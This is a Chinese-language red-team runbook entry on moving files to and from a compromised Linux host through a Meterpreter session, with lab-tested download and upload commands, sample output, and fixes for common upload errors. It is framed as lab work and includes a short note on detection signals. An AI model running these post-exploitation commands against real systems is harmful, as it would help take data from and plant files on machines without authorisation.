# Meterpreter 文件传输（R-MSF-15）

- 适用系统与版本：Linux 目标；实测 Metasploit Framework 6.5.7-dev。
- 前提：Meterpreter 会话；本地路径在**运行 msfconsole 的那台机上**必须存在。
- 占位符：`<LOCAL_PATH>`、`<REMOTE_PATH>`。
- 证据状态：靶场实测（`work/redteam/lab-20261224/raw/run7.txt` 第 179–186 行；`run8.txt` 第 47–55 行）。

## download 与 upload

```bash
# 从目标下载文件到本机；远端路径为目标视角、本地路径为攻击方视角
sessions -i 1 -C "download /etc/hostname /tmp/dl_hostname"
# 上传本机文件到目标
sessions -i 1 -C "upload <LOCAL_PATH> <REMOTE_PATH>"
```

实测输出（download）：

```text
[*] Downloaded 20.00 B of 20.00 B (100.0%): /etc/hostname -> /tmp/lab-20261224/work/dl_hostname/hostname
[*] Completed  : /etc/hostname -> /tmp/lab-20261224/work/dl_hostname/hostname
```

判读：download 的目标参数若给的是目录（或不存在的路径），Meterpreter 会把远端文件按原名存进该目录——上例实际落盘为 `.../dl_hostname/hostname`。上传同理，给全路径更可预期。

## 上传失败的典型原因

```text
[*] Running 'upload /tmp/xxx/session.rc /tmp/up_test.rc' on meterpreter session 1 (127.0.0.1)
[-] Error while running command upload: No such file or directory @ rb_file_s_stat - /tmp/xxx/session.rc
```

判读：`rb_file_s_stat` 报错卡在**本机**路径：WSL 里 `/tmp/...` 指的是 Linux 文件系统，项目文件在 `/mnt/e/...` 下时会找不到；把本地路径换为真实存在路径即可。修正后实测输出：

```text
[*] Uploading  : /mnt/e/.../session.rc -> /tmp/up_test.rc
[*] Uploaded -1.00 B of 265.00 B (-0.38%): ...
[*] Completed  : /mnt/e/.../session.rc -> /tmp/up_test.rc
```

随后 `ls -l /tmp/up_test.rc` 输出 `100644/rw-r--r--  265  fil  ... /tmp/up_test.rc`，字节数为 265 说明传输完整。

## 失败输出与下一分支

- `No such file or directory @ rb_file_s_stat - <path>`：本地路径不存在（或 WSL/Windows 路径映射错），先用 `ls <path>` 确认。
- `Error: Operation failed: 1` 一类：目标路径不可写或无权限，换目录。

## 对应检测观测

- 文件读取/写入的系统调用，以及下载文件的落盘位置与大小。

## 来源与许可

- 实测来自 MSF 6.5.7-dev（BSD）。
